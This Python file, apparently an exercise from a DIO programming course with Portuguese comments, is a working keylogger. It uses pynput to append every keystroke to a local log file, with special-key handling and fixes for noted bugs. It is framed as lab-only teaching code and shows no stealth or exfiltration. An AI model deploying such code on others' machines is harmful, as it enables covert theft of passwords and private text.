# keylogger_curso.py
# Versao do curso DIO: keylogger que trata teclas especiais.
# USO EDUCACIONAL: rode somente na sua propria maquina, em laboratorio.

from pynput import keyboard

# Teclas modificadoras que serao IGNORADAS (nao poluem o log)
IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,       # <- virgula que faltava (Bug 1)
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
}


def on_press(key):
    with open("log.txt", "a", encoding="utf-8") as f:
        try:
            # tecla "normal" (letra, numero, simbolo) -> tem .char
            f.write(key.char)
        except AttributeError:
            # tecla ESPECIAL -> nao tem .char, entao tratamos cada caso (Bug 2 e 3)
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write("[BACKSPACE]")
            elif key == keyboard.Key.esc:
                f.write("[ESC]")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}]")


print("Keylogger (versao curso) rodando. Para PARAR: aperte Ctrl+C no terminal.")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
